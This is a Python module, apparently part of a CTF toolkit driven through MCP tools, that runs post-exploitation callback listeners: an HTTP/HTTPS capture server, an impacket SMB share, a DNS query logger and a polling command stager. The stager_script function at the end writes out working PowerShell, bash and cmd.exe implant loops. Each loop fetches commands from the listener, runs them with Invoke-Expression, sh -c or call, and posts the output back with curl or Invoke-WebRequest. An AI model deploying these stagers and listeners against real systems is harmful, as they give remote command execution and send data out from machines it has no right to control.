"""Managed callback listeners for post-exploitation evidence collection.

Provides:
  * HTTP/HTTPS listener with request/body capture, file serving, flag extraction
  * A polling command stager (cmd.exe, PowerShell and bash templates)
  * Optional SMB share via impacket-smbserver
  * Optional DNS query logger (UDP)

Everything is stored under a per-listener directory:

    events.jsonl          one JSON object per request/DNS/SMB event
    artifacts/            request bodies, uploaded files, stager output
    stager/<sid>/         queued commands and outputs
    cert.pem / key.pem    self-signed TLS material when tls=True

No management endpoints are exposed over HTTP: the MCP tools call the
in-process objects directly. The target-facing surface is intentionally
limited to file serving, POST capture and stager polling.
"""
from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import shutil
import socket
import ssl
import struct
import subprocess
import threading
import time
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import unquote, urlsplit

from .flags import find_flags

WINDOWS_TOOLS = Path("/opt/ctf-toolkit/windows-tools")
MAX_BODY = 32 * 1024 * 1024
_LOCK = threading.Lock()
_HTTP: dict[int, "HTTPListener"] = {}
_DNS: dict[int, "DNSListener"] = {}
_SMB: dict[int, "SMBListener"] = {}


def now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _safe_name(value: str, default: str = "upload") -> str:
    value = unquote(value or "").strip().replace("\\", "/")
    value = value.rsplit("/", 1)[-1]
    value = re.sub(r"[^A-Za-z0-9._-]+", "_", value).strip("._")
    return (value or default)[:120]


def _sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


class ListenerBase:
    kind = "base"

    def __init__(self, storage: Path, label: str = "") -> None:
        self.storage = storage
        self.storage.mkdir(parents=True, exist_ok=True)
        (self.storage / "artifacts").mkdir(exist_ok=True)
        self.label = label or self.storage.name
        self.started_at = now()
        self._counter = 0
        self._event_lock = threading.Lock()

    # ---- event log -----------------------------------------------------
    def _next_id(self) -> int:
        with self._event_lock:
            self._counter += 1
            return self._counter

    def record(
        self,
        *,
        kind: str,
        path: str = "",
        method: str = "",
        remote: str = "",
        headers: dict[str, str] | None = None,
        body: bytes = b"",
        extra: dict[str, Any] | None = None,
        flag_regex: str = "",
    ) -> dict[str, Any]:
        event_id = self._next_id()
        artifact = ""
        digest = _sha256(body) if body else ""
        if body:
            name = f"{int(time.time())}-{event_id}-{_safe_name(path or kind)}"
            target = self.storage / "artifacts" / name
            target.write_bytes(body)
            artifact = str(target)
        text = ""
        if body:
            try:
                text = body.decode("utf-8", "replace")
            except Exception:
                text = body.decode("latin-1", "replace")
        flags = find_flags(text, flag_regex, source=f"{kind}:{path}") if text else []
        item = {
            "id": event_id,
            "time": now(),
            "kind": kind,
            "method": method,
            "path": path,
            "remote": remote,
            "headers": {k.lower(): v for k, v in (headers or {}).items()},
            "size": len(body),
            "sha256": digest,
            "artifact": artifact,
            "flags": flags,
            **(extra or {}),
        }
        with self._event_lock:
            with (self.storage / "events.jsonl").open("a", encoding="utf-8") as handle:
                handle.write(json.dumps(item, ensure_ascii=False) + "\n")
        return item

    def events(self, limit: int = 50, since_id: int = 0) -> list[dict]:
        path = self.storage / "events.jsonl"
        if not path.exists():
            return []
        items = []
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
            try:
                item = json.loads(line)
            except json.JSONDecodeError:
                continue
            if int(item.get("id", 0)) > since_id:
                items.append(item)
        return items[-limit:]

    def artifacts(self, limit: int = 100) -> list[dict]:
        folder = self.storage / "artifacts"
        if not folder.exists():
            return []
        files = sorted(folder.iterdir(), key=lambda p: p.stat().st_mtime, reverse=True)[:limit]
        return [
            {
                "name": item.name,
                "path": str(item),
                "size": item.stat().st_size,
                "sha256": _sha256(item.read_bytes()) if item.stat().st_size <= MAX_BODY else "",
            }
            for item in files
            if item.is_file()
        ]

    def status(self) -> dict[str, Any]:
        return {
            "kind": self.kind,
            "label": self.label,
            "storage": str(self.storage),
            "started_at": self.started_at,
            "events": len(self.events(limit=1_000_000)),
            "artifacts": len(self.artifacts(limit=100_000)),
        }

    # ---- stager ---------------------------------------------------------
    def stager_dir(self, session_id: str) -> Path:
        safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", session_id)[:80] or "default"
        folder = self.storage / "stager" / safe
        (folder / "outputs").mkdir(parents=True, exist_ok=True)
        return folder

    def stager_create(self, session_id: str = "") -> dict[str, Any]:
        sid = session_id or base64.urlsafe_b64encode(os.urandom(9)).decode().strip("=")
        folder = self.stager_dir(sid)
        (folder / "commands.jsonl").touch(exist_ok=True)
        return {"session_id": sid, "storage": str(folder)}

    def stager_queue(self, session_id: str, command: str) -> dict[str, Any]:
        folder = self.stager_dir(session_id)
        item = {"id": self._next_id(), "time": now(), "command": command, "state": "queued"}
        with self._event_lock:
            with (folder / "commands.jsonl").open("a", encoding="utf-8") as handle:
                handle.write(json.dumps(item, ensure_ascii=False) + "\n")
        return item

    def stager_pop(self, session_id: str) -> str:
        folder = self.stager_dir(session_id)
        path = folder / "commands.jsonl"
        with self._event_lock:
            if not path.exists():
                return "NOOP"
            lines = path.read_text(encoding="utf-8", errors="replace").splitlines()
            for index, line in enumerate(lines):
                try:
                    item = json.loads(line)
                except json.JSONDecodeError:
                    continue
                if item.get("state", "queued") == "queued":
                    item["state"] = "sent"
                    item["sent_at"] = now()
                    lines[index] = json.dumps(item, ensure_ascii=False)
                    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
                    return str(item.get("command", "NOOP"))
        return "NOOP"

    def stager_outputs(self, session_id: str, limit: int = 20) -> list[dict]:
        folder = self.stager_dir(session_id) / "outputs"
        result = []
        for item in sorted(folder.glob("*.json"), key=lambda p: p.stat().st_mtime, reverse=True)[:limit]:
            try:
                result.append(json.loads(item.read_text(encoding="utf-8", errors="replace")))
            except json.JSONDecodeError:
                continue
        return result

    def stager_save_output(self, session_id: str, body: bytes, remote: str = "", headers: dict[str, str] | None = None) -> dict:
        folder = self.stager_dir(session_id) / "outputs"
        event_id = self._next_id()
        name = f"{int(time.time())}-{event_id}"
        (folder / f"{name}.bin").write_bytes(body)
        text = body.decode("utf-8", "replace")
        record = {
            "id": event_id,
            "time": now(),
            "session_id": session_id,
            "remote": remote,
            "size": len(body),
            "sha256": _sha256(body),
            "text": text[:100_000],
            "flags": find_flags(text, source=f"stager:{session_id}"),
            "exit_code": (headers or {}).get("X-Exit-Code", ""),
        }
        (folder / f"{name}.json").write_text(json.dumps(record, ensure_ascii=False), encoding="utf-8")
        self.record(kind="stager_output", path=f"/stager/{session_id}/out", method="POST", remote=remote, headers=headers, body=body, extra={"session_id": session_id})
        return record

    def stager_status(self, session_id: str = "") -> dict[str, Any]:
        if session_id:
            folder = self.stager_dir(session_id)
            commands = []
            path = folder / "commands.jsonl"
            if path.exists():
                for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
                    try:
                        commands.append(json.loads(line))
                    except json.JSONDecodeError:
                        continue
            return {
                "session_id": session_id,
                "queued": sum(1 for item in commands if item.get("state") == "queued"),
                "sent": sum(1 for item in commands if item.get("state") == "sent"),
                "commands": commands[-20:],
                "outputs": self.stager_outputs(session_id, limit=10),
            }
        root = self.storage / "stager"
        sessions = sorted(item.name for item in root.iterdir() if item.is_dir()) if root.exists() else []
        return {"sessions": sessions}


class _HTTPHandler(BaseHTTPRequestHandler):
    server_version = "ctf-listener/1.0"
    protocol_version = "HTTP/1.1"

    @property
    def listener(self) -> "HTTPListener":
        return self.server.listener  # type: ignore[attr-defined]

    def _send(self, code: int, body: bytes = b"", content_type: str = "text/plain; charset=utf-8") -> None:
        self.send_response(code)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if body:
            self.wfile.write(body)

    def _body(self) -> bytes:
        try:
            length = int(self.headers.get("Content-Length", "0") or 0)
        except ValueError:
            length = 0
        if length <= 0:
            return b""
        return self.rfile.read(min(length, MAX_BODY))

    def _headers(self) -> dict[str, str]:
        return {key: value for key, value in self.headers.items()}

    def do_GET(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        path = parsed.path
        parts = [unquote(part) for part in path.split("/") if part]
        if len(parts) >= 3 and parts[0] == "stager" and parts[2].startswith("script"):
            kind = parts[2].split(".", 1)[1] if "." in parts[2] else "cmd"
            kind = {"bat": "cmd", "ps1": "powershell", "sh": "bash"}.get(kind, kind)
            host = self.headers.get("Host") or f"{self.listener.host}:{self.listener.port}"
            base = f"{'https' if self.listener.tls else 'http'}://{host}"
            script = stager_script(kind, base, parts[1], 3)
            self._send(200, script.encode(), "text/plain; charset=utf-8")
            return
        if len(parts) >= 3 and parts[0] == "stager" and parts[2] == "cmd":
            command = self.listener.stager_pop(parts[1])
            self.listener.record(kind="stager_poll", path=self.path, method="GET", remote=self.client_address[0], headers=self._headers())
            self._send(200, command.encode())
            return
        if len(parts) >= 3 and parts[0] == "stager" and parts[2] == "status":
            payload = json.dumps(self.listener.stager_status(parts[1])).encode()
            self._send(200, payload, "application/json")
            return
        if path == "/health":
            self._send(200, json.dumps(self.listener.status()).encode(), "application/json")
            return
        if path.startswith("/tools/"):
            name = _safe_name(path[len("/tools/"):])
            target = WINDOWS_TOOLS / name
            if target.is_file():
                self._send(200, target.read_bytes(), "application/octet-stream")
            else:
                self._send(404, b"not found")
            self.listener.record(kind="tool_download", path=self.path, method="GET", remote=self.client_address[0], headers=self._headers())
            return
        self.listener.record(kind="http", path=self.path, method="GET", remote=self.client_address[0], headers=self._headers(), body=parsed.query.encode())
        self._serve_file(parts)

    def _serve_file(self, parts: list[str]) -> None:
        root = self.listener.root
        if not root or not root.exists():
            self._send(404, b"not found")
            return
        relative = Path(*parts) if parts else Path("index.html")
        target = (root / relative).resolve()
        try:
            target.relative_to(root.resolve())
        except ValueError:
            self._send(403, b"forbidden")
            return
        if target.is_dir():
            target = target / "index.html"
        if target.is_file():
            data = target.read_bytes()
            content_type = "application/octet-stream"
            if target.suffix.lower() in {".html", ".htm"}:
                content_type = "text/html; charset=utf-8"
            elif target.suffix.lower() in {".txt", ".ps1", ".bat", ".sh", ".xml", ".json"}:
                content_type = "text/plain; charset=utf-8"
            self._send(200, data, content_type)
        else:
            self._send(404, b"not found")

    def do_POST(self) -> None:  # noqa: N802
        parsed = urlsplit(self.path)
        parts = [unquote(part) for part in parsed.path.split("/") if part]
        body = self._body()
        if len(parts) >= 3 and parts[0] == "stager" and parts[2] == "out":
            self.listener.stager_save_output(parts[1], body, self.client_address[0], self._headers())
            self._send(200, b"OK")
            return
        self.listener.record(kind="http", path=self.path, method="POST", remote=self.client_address[0], headers=self._headers(), body=body)
        self._send(200, b"OK")

    def do_PUT(self) -> None:  # noqa: N802
        body = self._body()
        self.listener.record(kind="http", path=self.path, method="PUT", remote=self.client_address[0], headers=self._headers(), body=body)
        self._send(200, b"OK")

    def log_message(self, fmt: str, *args: Any) -> None:
        return


class _ThreadingHTTPServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True


class HTTPListener(ListenerBase):
    kind = "http"

    def __init__(self, host: str, port: int, root: Path | None, tls: bool = False, storage: Path | None = None, label: str = "") -> None:
        super().__init__(storage or Path("/tmp/ctf-listener"), label=label)
        self.host = host
        self.port = port
        self.root = root
        self.tls = tls
        self._httpd: _ThreadingHTTPServer | None = None
        self._thread: threading.Thread | None = None

    def start(self) -> None:
        httpd = _ThreadingHTTPServer((self.host, self.port), _HTTPHandler)
        httpd.listener = self  # type: ignore[attr-defined]
        if self.tls:
            cert, key = self._ensure_cert()
            context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            context.load_cert_chain(certfile=str(cert), keyfile=str(key))
            httpd.socket = context.wrap_socket(httpd.socket, server_side=True)
        self._httpd = httpd
        self._thread = threading.Thread(target=httpd.serve_forever, daemon=True, name=f"ctf-http-{self.port}")
        self._thread.start()
        time.sleep(0.2)

    def _ensure_cert(self) -> tuple[Path, Path]:
        cert = self.storage / "cert.pem"
        key = self.storage / "key.pem"
        if cert.exists() and key.exists():
            return cert, key
        from cryptography import x509
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        from cryptography.x509.oid import NameOID
        import datetime as dt
        import ipaddress

        private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "ctf-callback")])
        alt = [x509.DNSName("localhost"), x509.IPAddress(ipaddress.ip_address("127.0.0.1"))]
        if self.host not in ("0.0.0.0", "::", ""):
            try:
                alt.append(x509.IPAddress(ipaddress.ip_address(self.host)))
            except ValueError:
                alt.append(x509.DNSName(self.host))
        certificate = (
            x509.CertificateBuilder()
            .subject_name(subject)
            .issuer_name(subject)
            .public_key(private_key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=1))
            .not_valid_after(dt.datetime.now(dt.timezone.utc) + dt.timedelta(days=30))
            .add_extension(x509.SubjectAlternativeName(alt), critical=False)
            .sign(private_key, hashes.SHA256())
        )
        key.write_bytes(private_key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.TraditionalOpenSSL, serialization.NoEncryption()))
        cert.write_bytes(certificate.public_bytes(serialization.Encoding.PEM))
        key.chmod(0o600)
        return cert, key

    def stop(self) -> None:
        if self._httpd:
            self._httpd.shutdown()
            self._httpd.server_close()
        if self._thread:
            self._thread.join(timeout=3)

    def status(self) -> dict[str, Any]:
        info = super().status()
        info.update({
            "host": self.host,
            "port": self.port,
            "scheme": "https" if self.tls else "http",
            "root": str(self.root) if self.root else "",
            "url": f"{'https' if self.tls else 'http'}://{self.host}:{self.port}/",
        })
        return info


class SMBListener(ListenerBase):
    kind = "smb"

    def __init__(self, port: int = 445, share: str = "share", username: str = "", password: str = "", storage: Path | None = None) -> None:
        super().__init__(storage or Path("/tmp/ctf-smb"), label=share)
        self.port = port
        self.share = share
        self.username = username
        self.password = password
        self.root = self.storage / "share"
        self.root.mkdir(parents=True, exist_ok=True)
        self._proc: subprocess.Popen | None = None

    def start(self) -> None:
        exe = shutil.which("impacket-smbserver") or shutil.which("smbserver.py")
        if not exe:
            raise RuntimeError("impacket-smbserver not found (install impacket)")
        cmd = [exe, "-smb2support", "-port", str(self.port)]
        if self.username:
            cmd += ["-username", self.username]
        if self.password:
            cmd += ["-password", self.password]
        cmd += [self.share, str(self.root)]
        log = (self.storage / "smb.log").open("ab")
        self._proc = subprocess.Popen(cmd, stdout=log, stderr=subprocess.STDOUT)
        time.sleep(1.0)
        if self._proc.poll() is not None:
            raise RuntimeError(f"SMB listener exited; see {self.storage / 'smb.log'}")

    def stop(self) -> None:
        if self._proc and self._proc.poll() is None:
            self._proc.terminate()
            try:
                self._proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self._proc.kill()

    def status(self) -> dict[str, Any]:
        info = super().status()
        files = []
        for item in sorted(self.root.rglob("*"), key=lambda p: p.stat().st_mtime, reverse=True)[:50]:
            if item.is_file():
                files.append({"name": item.name, "size": item.stat().st_size, "path": str(item)})
        info.update({
            "port": self.port,
            "share": self.share,
            "root": str(self.root),
            "running": bool(self._proc and self._proc.poll() is None),
            "files": files,
        })
        return info


class DNSListener(ListenerBase):
    kind = "dns"

    def __init__(self, host: str = "0.0.0.0", port: int = 53, storage: Path | None = None) -> None:
        super().__init__(storage or Path("/tmp/ctf-dns"), label="dns")
        self.host = host
        self.port = port
        self._sock: socket.socket | None = None
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()

    def start(self) -> None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self.port))
        sock.settimeout(1.0)
        self._sock = sock
        self._thread = threading.Thread(target=self._serve, daemon=True, name=f"ctf-dns-{self.port}")
        self._thread.start()

    def _serve(self) -> None:
        assert self._sock is not None
        while not self._stop.is_set():
            try:
                data, addr = self._sock.recvfrom(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            qname = self._parse_qname(data)
            if qname:
                self.record(kind="dns", path=qname, remote=f"{addr[0]}:{addr[1]}", body=qname.encode(), extra={"qname": qname})
            self._reply_nxdomain(data, addr)

    @staticmethod
    def _parse_qname(packet: bytes) -> str:
        if len(packet) < 12:
            return ""
        offset = 12
        labels = []
        while offset < len(packet):
            length = packet[offset]
            offset += 1
            if length == 0:
                break
            if length & 0xC0:
                break
            labels.append(packet[offset:offset + length].decode("ascii", "replace"))
            offset += length
        return ".".join(labels)

    def _reply_nxdomain(self, packet: bytes, addr: tuple[str, int]) -> None:
        if len(packet) < 12 or self._sock is None:
            return
        # Copy the header and question, set QR=1, RD=1, RA=1, RCODE=3 (NXDOMAIN).
        question_end = 12
        while question_end < len(packet) and packet[question_end] != 0:
            question_end += 1 + packet[question_end]
        question_end = min(len(packet), question_end + 5)
        header = bytearray(packet[:12])
        header[2] |= 0x80
        header[3] = (header[3] & 0xF0) | 0x03
        header[6:8] = b"\x00\x00"
        header[8:10] = b"\x00\x00"
        header[10:12] = b"\x00\x00"
        try:
            self._sock.sendto(bytes(header) + packet[12:question_end], addr)
        except OSError:
            pass

    def stop(self) -> None:
        self._stop.set()
        if self._sock:
            self._sock.close()
        if self._thread:
            self._thread.join(timeout=3)

    def status(self) -> dict[str, Any]:
        info = super().status()
        info.update({"host": self.host, "port": self.port})
        return info


# ---------------------------------------------------------------------------
# MCP-facing helpers
# ---------------------------------------------------------------------------
def start_http(
    *,
    port: int,
    host: str = "0.0.0.0",
    storage: Path,
    root: Path | None = None,
    tls: bool = False,
    label: str = "",
) -> HTTPListener:
    with _LOCK:
        existing = _HTTP.get(port)
        if existing:
            return existing
        listener = HTTPListener(host=host, port=port, root=root, tls=tls, storage=storage, label=label)
        listener.start()
        _HTTP[port] = listener
        return listener


def stop_http(port: int) -> bool:
    with _LOCK:
        listener = _HTTP.pop(port, None)
    if not listener:
        return False
    listener.stop()
    return True


def http_listeners() -> list[HTTPListener]:
    return list(_HTTP.values())


def start_smb(*, port: int, storage: Path, share: str = "share", username: str = "", password: str = "") -> SMBListener:
    with _LOCK:
        existing = _SMB.get(port)
        if existing:
            return existing
        listener = SMBListener(port=port, share=share, username=username, password=password, storage=storage)
        listener.start()
        _SMB[port] = listener
        return listener


def stop_smb(port: int) -> bool:
    with _LOCK:
        listener = _SMB.pop(port, None)
    if not listener:
        return False
    listener.stop()
    return True


def smb_listeners() -> list[SMBListener]:
    return list(_SMB.values())


def start_dns(*, port: int, storage: Path, host: str = "0.0.0.0") -> DNSListener:
    with _LOCK:
        existing = _DNS.get(port)
        if existing:
            return existing
        listener = DNSListener(host=host, port=port, storage=storage)
        listener.start()
        _DNS[port] = listener
        return listener


def stop_dns(port: int) -> bool:
    with _LOCK:
        listener = _DNS.pop(port, None)
    if not listener:
        return False
    listener.stop()
    return True


def dns_listeners() -> list[DNSListener]:
    return list(_DNS.values())


def stager_script(kind: str, url: str, session_id: str, interval: int = 3) -> str:
    """Return a CRLF-safe stager for the requested shell."""
    base = url.rstrip("/")
    if kind == "powershell":
        return (
            f"$ErrorActionPreference='SilentlyContinue'\r\n"
            f"$b='{base}/stager/{session_id}'\r\n"
            f"while($true){{\r\n"
            f"  $c=(Invoke-WebRequest -UseBasicParsing \"$b/cmd\").Content\r\n"
            f"  if($c -and $c -ne 'NOOP'){{\r\n"
            f"    $o=(Invoke-Expression $c 2>&1 | Out-String)\r\n"
            f"    Invoke-WebRequest -UseBasicParsing -Method POST -Body $o \"$b/out\" | Out-Null\r\n"
            f"  }}\r\n"
            f"  Start-Sleep -Seconds {interval}\r\n"
            f"}}\r\n"
        )
    if kind == "bash":
        return (
            "#!/bin/sh\n"
            f"B='{base}/stager/{session_id}'\n"
            "while true; do\n"
            "  C=$(curl -fsS \"$B/cmd\" 2>/dev/null)\n"
            "  if [ -n \"$C\" ] && [ \"$C\" != NOOP ]; then\n"
            "    O=$(sh -c \"$C\" 2>&1)\n"
            "    printf '%s' \"$O\" | curl -fsS --data-binary @- \"$B/out\" >/dev/null 2>&1\n"
            "  fi\n"
            f"  sleep {interval}\n"
            "done\n"
        )
    # cmd.exe / .bat
    return (
        "@echo off\r\n"
        "setlocal\r\n"
        f"set B={base}/stager/{session_id}\r\n"
        ":loop\r\n"
        "curl -fsS \"%B%/cmd\" -o \"%TEMP%\\ctfc.bat\" 2>nul\r\n"
        "if not exist \"%TEMP%\\ctfc.bat\" goto sleep\r\n"
        "findstr /C:\"NOOP\" \"%TEMP%\\ctfc.bat\" >nul 2>&1 && goto sleep\r\n"
        "call \"%TEMP%\\ctfc.bat\" > \"%TEMP%\\ctfo.txt\" 2>&1\r\n"
        "curl -fsS --data-binary @\"%TEMP%\\ctfo.txt\" \"%B%/out\" >nul 2>&1\r\n"
        ":sleep\r\n"
        f"timeout /t {interval} /nobreak >nul\r\n"
        "goto loop\r\n"
    )
